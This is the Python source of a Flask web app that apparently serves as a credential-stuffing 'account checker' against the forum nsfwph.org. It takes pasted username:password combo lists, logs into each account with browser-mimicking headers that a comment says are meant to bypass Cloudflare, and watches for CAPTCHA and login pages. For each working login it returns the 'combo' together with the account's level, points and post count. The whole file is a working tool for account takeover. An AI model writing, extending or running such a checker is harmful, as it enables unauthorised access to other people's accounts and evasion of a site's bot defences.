import os
import re
import time
import requests
import json
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse
from flask import Flask, request, jsonify, render_template

app = Flask(__name__)

# ============================================================
# YOUR ORIGINAL LOGIC (UNTOUCHED)
# ============================================================
BASE_URL = "https://nsfwph.org"
DELAY = 2
TIMEOUT = 20

# UPDATED HEADERS: More aggressive to bypass Cloudflare
HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.5",
    "Accept-Encoding": "gzip, deflate, br",
    "DNT": "1",
    "Connection": "keep-alive",
    "Upgrade-Insecure-Requests": "1",
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-Site": "none",
    "Sec-Fetch-User": "?1",
    "Cache-Control": "max-age=0"
}

def new_session():
    session = requests.Session()
    session.headers.update(HEADERS)
    return session

def get_page(session, url):
    try:
        return session.get(url, timeout=TIMEOUT, allow_redirects=True)
    except requests.RequestException:
        return None

def captcha_detected(html):
    if not html: return False
    text = BeautifulSoup(html, "html.parser").get_text(" ", strip=True).lower()
    markers = ["captcha", "recaptcha", "hcaptcha", "cloudflare challenge", "verify you are human", "security check", "just a moment"]
    return any(marker in text for marker in markers)

def looks_like_login(response):
    if response is None: return True
    if "/login" in response.url.lower(): return True
    html = response.text.lower()
    markers = ['name="login"', 'name="password"', 'type="password"']
    return sum(1 for marker in markers if marker in html) >= 2

def get_login_form(response):
    soup = BeautifulSoup(response.text, "html.parser")
    form = soup.find("form", id="pageLogin")
    if form is None:
        for candidate in soup.find_all("form"):
            has_login = candidate.find("input", attrs={"name": "login"})
            has_password = candidate.find("input", attrs={"name": "password"})
            if has_login and has_password:
                form = candidate
                break
    return form

def login_account(session, username, password):
    login_page_url = urljoin(BASE_URL, "/login/")
    response = get_page(session, login_page_url)
    
    if response is None: return (False, "LOGIN PAGE REQUEST ERROR")
    
    # --- DEBUGGING LOGIC ADDED HERE ---
    if response.status_code == 403:
        return (False, "CLOUDFLARE BLOCK (403 FORBIDDEN)")
        
    if captcha_detected(response.text): 
        return (False, "CAPTCHA / SECURITY CHECK")

    form = get_login_form(response)
    if form is None: 
        # If form not found, return the status code and a snippet to help debug
        snippet = response.text[:100].replace('\n', ' ').replace('\r', '')
        return (False, f"FORM NOT FOUND (Status: {response.status_code} | HTML: {snippet})")

    action = form.get("action", "/login/login")
    submit_url = urljoin(response.url, action)
    data = {}

    for input_tag in form.find_all("input"):
        name = input_tag.get("name")
        if not name: continue
        input_type = input_tag.get("type", "text").lower()
        if input_type in ("hidden", "submit"):
            data[name] = input_tag.get("value", "")

    data["login"] = username
    data["password"] = password
    data["remember"] = "1"
    data.setdefault("cookie_check", "1")
    data.setdefault("redirect", "/account/")

    try:
        login_response = session.post(submit_url, data=data, timeout=TIMEOUT, allow_redirects=True, headers={
            "Referer": response.url, "Origin": BASE_URL, "User-Agent": HEADERS["User-Agent"]
        })
    except requests.RequestException as e:
        return (False, f"LOGIN REQUEST ERROR: {e}")

    if captcha_detected(login_response.text): return (False, "CAPTCHA / SECURITY CHECK")

    account_response = get_page(session, BASE_URL + "/account/")
    if account_response is None: return (False, "ACCOUNT PAGE REQUEST ERROR")
    if captcha_detected(account_response.text): return (False, "CAPTCHA / SECURITY CHECK")
    if looks_like_login(account_response): return (False, "LOGIN FAILED (Wrong Password)")

    return (True, "LOGIN SUCCESSFUL")

def find_profile_url(session, username):
    response = get_page(session, BASE_URL + "/account/")
    if response is None or looks_like_login(response): return None
    soup = BeautifulSoup(response.text, "html.parser")
    username_lower = username.strip().lower()

    for a in soup.find_all("a", href=True):
        text = a.get_text(" ", strip=True)
        href = a.get("href", "")
        if text.lower() == username_lower and "/members/" in href:
            return urljoin(BASE_URL, href)

    for a in soup.find_all("a", href=True):
        href = a.get("href", "")
        if "/members/" not in href: continue
        full_url = urljoin(BASE_URL, href)
        parsed = urlparse(full_url)
        if parsed.netloc == "nsfwph.org" or parsed.netloc.endswith(".nsfwph.org"):
            return full_url
    return None

def extract_points(html):
    if not html: return None
    soup = BeautifulSoup(html, "html.parser")
    for element in soup.find_all(string=re.compile(r"^\s*Points\s*$", re.I)):
        parent = element.parent
        if parent:
            text = parent.get_text(" ", strip=True)
            match = re.search(r"Points\s*[:\-]?\s*([\d,]+(?:\.\d+)?)", text, re.I)
            if match: return match.group(1)
    for tag in soup.find_all(["li", "div", "dl", "dt", "dd", "aside", "span"]):
        text = tag.get_text(" ", strip=True)
        if not text or len(text) > 500: continue
        match = re.search(r"\bPoints\b\s*[:\-]?\s*([\d,]+(?:\.\d+)?)", text, re.I)
        if match: return match.group(1)
    patterns = [r">Points<[^>]*>\s*([\d,]+)", r"Points\s*</[^>]+>\s*<[^>]+>\s*([\d,]+)", r"Points\s*[:\-]\s*([\d,]+)"]
    for pattern in patterns:
        match = re.search(pattern, html, re.I)
        if match: return match.group(1)
    return None

def extract_labeled_value(soup, labels):
    for dt in soup.find_all("dt"):
        label = dt.get_text(" ", strip=True).strip().lower()
        for wanted in labels:
            if label == wanted.lower():
                dd = dt.find_next_sibling("dd")
                if dd:
                    value = dd.get_text(" ", strip=True)
                    if value: return value
    for element in soup.find_all(string=re.compile("|".join(re.escape(x) for x in labels), re.I)):
        parent = element.parent
        if parent is None: continue
        text = parent.get_text(" ", strip=True)
        for wanted in labels:
            pattern = r"\b" + re.escape(wanted) + r"\s*[:\-]?\s*(.+)"
            match = re.search(pattern, text, re.I)
            if match:
                value = match.group(1).strip()
                if value: return value
        next_element = parent.find_next()
        if next_element:
            value = next_element.get_text(" ", strip=True)
            if value and value.lower() not in [x.lower() for x in labels]:
                return value
    return None

def extract_number_by_label(soup, labels):
    for dt in soup.find_all("dt"):
        label = dt.get_text(" ", strip=True).lower()
        if not any(label == wanted.lower() or wanted.lower() in label for wanted in labels): continue
        dd = dt.find_next_sibling("dd")
        if dd:
            value = dd.get_text(" ", strip=True)
            match = re.search(r"[\d,]+(?:\.\d+)?", value)
            if match: return match.group(0)
    full_text = soup.get_text(" ", strip=True)
    for label in labels:
        pattern = r"\b" + re.escape(label) + r"\b\s*[:\-]?\s*([\d,]+(?:\.\d+)?)"
        match = re.search(pattern, full_text, re.I)
        if match: return match.group(1)
    return None

def extract_forum_level(soup, username):
    selectors = [".memberHeader-blurb", ".memberTooltip-blurb", ".userTitle", ".memberHeader-userTitle", ".memberTooltip-userTitle", ".userTitle-rank"]
    for selector in selectors:
        for element in soup.select(selector):
            value = element.get_text(" ", strip=True)
            if not value or value.lower() == username.lower() or len(value) > 100: continue
            return value
    for element in soup.find_all(class_=re.compile(r"(title|blurb|rank)", re.I)):
        value = element.get_text(" ", strip=True)
        if not value or value.lower() == username.lower() or len(value) > 100: continue
        ignored = ["joined", "last seen", "posts", "reaction", "points", "message"]
        if value.lower() in ignored: continue
        return value
    joined_element = soup.find(string=re.compile(r"^\s*Joined\s*:?", re.I))
    if joined_element:
        parent = joined_element.parent
        if parent:
            container = parent.parent
            if container:
                text = container.get_text(" ", strip=True)
                match = re.search(r"^(.+?)\s+Joined\s*:?", text, re.I)
                if match:
                    value = match.group(1).strip()
                    if value and value.lower() != username.lower(): return value
    return None

def extract_profile_stats(html, username):
    if not html:
        return {"forum_level": None, "joined": None, "last_seen": None, "posts": None, "reaction": None, "points": None}
    soup = BeautifulSoup(html, "html.parser")
    forum_level = extract_forum_level(soup, username)
    joined = extract_labeled_value(soup, ["Joined"])
    if joined: joined = re.split(r"\bLast seen\b|\bPosts?\b|\bReaction\b|\bPoints\b", joined, flags=re.I)[0].strip()
    last_seen = extract_labeled_value(soup, ["Last seen"])
    if last_seen: last_seen = re.split(r"\bPosts?\b|\bReaction\b|\bPoints\b", last_seen, flags=re.I)[0].strip()
    posts = extract_number_by_label(soup, ["Posts", "Messages"])
    reaction = extract_number_by_label(soup, ["Reaction", "Reaction score", "Reaction Score"])
    points = extract_points(html)
    return {"forum_level": forum_level, "joined": joined, "last_seen": last_seen, "posts": posts, "reaction": reaction, "points": points}

def check_authenticated_pages(session, username):
    pages = ["/", "/account/", "/account/account-details/"]
    for path in pages:
        url = urljoin(BASE_URL, path)
        response = get_page(session, url)
        if response is None: continue
        if captcha_detected(response.text): return (None, "CAPTCHA / SECURITY CHECK")
        if looks_like_login(response): return (None, "SESSION EXPIRED")

    profile_url = find_profile_url(session, username)
    if not profile_url: return (None, "PROFILE NOT FOUND")
    response = get_page(session, profile_url)
    if response is None: return (None, "PROFILE REQUEST ERROR")
    if captcha_detected(response.text): return (None, "CAPTCHA / SECURITY CHECK")
    if looks_like_login(response): return (None, "SESSION EXPIRED")

    profile_stats = extract_profile_stats(response.text, username)

    if profile_stats["points"] is None:
        for path in pages:
            url = urljoin(BASE_URL, path)
            page_response = get_page(session, url)
            if page_response is None: continue
            if captcha_detected(page_response.text): return (None, "CAPTCHA / SECURITY CHECK")
            if looks_like_login(page_response): return (None, "SESSION EXPIRED")
            points = extract_points(page_response.text)
            if points is not None:
                profile_stats["points"] = points
                break

    about_url = profile_url.rstrip("/") + "/about"
    about_response = get_page(session, about_url)
    if about_response is not None:
        if captcha_detected(about_response.text): return (None, "CAPTCHA / SECURITY CHECK")
        if not looks_like_login(about_response):
            about_stats = extract_profile_stats(about_response.text, username)
            for key in profile_stats:
                if profile_stats[key] is None and about_stats.get(key) is not None:
                    profile_stats[key] = about_stats[key]

    found_any = any(value is not None for value in profile_stats.values())
    if not found_any: return (None, "PROFILE DATA NOT FOUND")
    return (profile_stats, profile_url)

def check_account(username, password):
    session = new_session()
    try:
        logged_in, status = login_account(session, username, password)
        if not logged_in: return (None, status)
        profile_data, source = check_authenticated_pages(session, username)
        if profile_data is None: return (None, source)
        return (profile_data, None)
    except Exception as e:
        return (None, f"ERROR: {e}")
    finally:
        session.close()

# ============================================================
# ROUTES
# ============================================================
@app.route('/')
def index():
    return render_template('index.html')

@app.route('/check', methods=['POST'])
def api_check():
    data = request.json
    raw_accounts = data.get('accounts', '')
    accounts = []
    
    for line in raw_accounts.splitlines():
        line = line.strip()
        if not line or line.startswith("#") or ":" not in line: continue
        username, password = line.split(":", 1)
        username, password = username.strip(), password.strip()
        if username: accounts.append((username, password))
    
    if not accounts:
        return jsonify({"error": "No valid accounts found"}), 400

    def generate():
        for index, (username, password) in enumerate(accounts, 1):
            yield json.dumps({"type": "log", "message": f"[{index}/{len(accounts)}] Targeting: {username}", "level": "warning"}) + "\n"
            
            profile_data, error = check_account(username, password)
            
            if profile_data:
                yield json.dumps({
                    "type": "result",
                    "username": username,
                    "combo": f"{username}:{password}",
                    "forum_level": profile_data.get('forum_level', 'N/A'),
                    "points": profile_data.get('points', '0'),
                    "joined": profile_data.get('joined', 'N/A'),
                    "posts": profile_data.get('posts', '0')
                }) + "\n"
            else:
                yield json.dumps({"type": "error", "username": username, "message": error}) + "\n"
            
            if index < len(accounts):
                time.sleep(DELAY)
                
        yield json.dumps({"type": "done"}) + "\n"

    return app.response_class(generate(), mimetype='application/json')

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
